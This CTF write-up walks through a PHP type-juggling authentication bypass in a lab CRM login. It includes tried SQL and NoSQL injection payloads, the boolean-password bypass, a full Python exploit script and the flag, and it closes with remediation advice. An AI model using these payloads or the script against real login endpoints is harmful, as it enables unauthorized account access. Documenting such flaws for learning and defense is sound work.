---
title: "Hack The Holidays CTF 2026: RelationWho (Web, PHP Type Juggling)"
description: "A login bypassed by sending something other than a string as the password."
date: 2026-12-28 20:20:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, authentication-bypass, type-juggling, php]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / Authentication bypass (PHP type juggling) |
| **Difficulty** | Easy (100 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{6795e4b73caa2beb30ba9ec2060f3c09}` |
| **Solved By** | **0xR3v3ng3r** |

---

### Authentication bypass through PHP type juggling

**Overview.** RelationWho (app "Relately") is an internal CRM with a sign-in page exposed on the internet. The briefing clearly invites us to start at the login. The challenge author's handle, @dracula, is a nod (vampire, SQL, "injection"), but the real flaw is elsewhere.

**Reconnaissance.** The login page submits, through the `login.js` JavaScript, a JSON body to a PHP API:

```js
fetch("/api/login.php", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  credentials: "include",
  body: JSON.stringify({ username: u, password: p }),
});
```

![The login flow](/assets/img/posts/hack-the-holidays-2026/relationwho/fig1_login.png){: .shadow .rounded-10 }

Key points: a PHP backend (`/api/login.php`), JSON input, a `{ok:bool, error}` response. Internal pages (`/dashboard.php`, `/contacts.php`, `/settings.php`) redirect to the login until authenticated. We first try the classics: SQLi (`' OR '1'='1' -- `, UNION, time-based blind with `SLEEP`), no effect, no error, no delay; NoSQL injection via JSON objects (`{"$ne":null}`), also fails. So the login is neither SQLi nor NoSQL. Think PHP.

**The vulnerability: PHP type juggling.** Because the input is JSON, we can send something other than a string for `password`: a boolean, a number, an array. PHP is notorious for its loose comparisons (`==`) and type juggling. If the verification code looks like:

```php
if ($input_password == $stored_password) { /* logged in */ }
```

then, in PHP, `true == "any_non_empty_string"` is `true`. So we send `password: true` (a JSON boolean): the loose comparison between `true` and the stored hash/password (a non-empty string) is true, and we are authenticated without knowing the password. Testing a few common usernames, `admin` works:

```json
{"username": "admin", "password": true}   ->   {"ok": true}
```

![Bypass through type juggling](/assets/img/posts/hack-the-holidays-2026/relationwho/fig2_bypass.png){: .shadow .rounded-10 }

This is an authentication bypass through type juggling (CWE-697: incorrect comparison).

**Flag capture.** Logged in as admin (Alex Okafor), the PHP session (`PHPSESSID`) grants access to the internal pages. Browsing them, the flag is on `/settings.php`:

![Admin access and flag](/assets/img/posts/hack-the-holidays-2026/relationwho/fig3_flag.png){: .shadow .rounded-10 }

**Flag:** `WEBVERSE{6795e4b73caa2beb30ba9ec2060f3c09}`

### Final exploit (A to Z)

`exploit.py` sends `POST /api/login.php` with `{"username":"admin","password":true}`, keeps the session cookie, then reads `/settings.php` to extract the flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "RelationWho" (Hack The Holiday's 2026, EASY, 100 pts)
------------------------------------------------------------------------------
CRM "Relately". Le login (POST /api/login.php) accepte du JSON {username,password}
et compare le mot de passe de maniere LACHE (==) en PHP. En envoyant
password = true (booleen JSON), la comparaison lache true == <hash> vaut true
=> bypass d'authentification (type juggling). On se connecte en admin et le
flag est sur /settings.php.

Usage : python exploit.py https://<instance>...
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def main():
    # Type juggling : password booleen true -> comparaison lache cote PHP
    r = S.post(BASE + "/api/login.php",
               json={"username": "admin", "password": True}, timeout=20)
    print("[*] login admin / password=true ->", r.text.strip())

    # session etablie (cookie PHPSESSID) -> on lit les pages internes
    for p in ["/settings.php", "/dashboard.php", "/contacts.php"]:
        t = S.get(BASE + p, timeout=20).text
        m = re.search(r"WEBVERSE\{[^}]+\}", t)
        print(f"[*] {p:<16} -> {'FLAG!' if m else 'ok'}")
        if m:
            print("\n[+] FLAG :", m.group(0)); return
    print("[-] flag non trouve")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** The login is a PHP API that receives a JSON `{username, password}`. It resists SQL and NoSQL injection, but because the input is typed (JSON), we can send `password` as a boolean. The PHP code compares the password with the loose `==` operator; `true == "<non-empty string>"` is true in PHP. Sending `{"username":"admin","password":true}` authenticates us as admin with no password. The resulting session grants access to the internal pages, and the flag is on `/settings.php`.

**The logic behind the challenge.** The flaw is PHP type juggling leading to an authentication bypass (CWE-697 / CWE-287). The "@dracula" handle and the login shape deliberately steer toward SQLi (a decoy); the real cause is accepting untyped input (JSON allows booleans/arrays) combined with a loose `==` comparison. In PHP, `true == "x"`, `0 == "abc"` (older versions), `"0e123" == "0e456"` (magic hashes) are all classic traps. The challenge is a reminder that a badly written password check can be bypassed without ever touching the database.

**How to fix it.** The password check must use strict, safe comparisons: `password_verify($input, $hash)` (which expects a string and runs a constant-time comparison), never `==` nor even `===` on raw hashes. Also validate/type the inputs: reject any `username`/`password` that is not a string (`is_string(...)`), which immediately neutralizes booleans or arrays sent via JSON. As defense in depth: hash passwords with `password_hash()` (bcrypt/argon2), rate-limit attempts (anti-bruteforce), and do not place the flag/secret directly readable in an admin page, so that even if authentication fell, the secret would not be served in clear.

---

*Challenge solved by **0xR3v3ng3r***
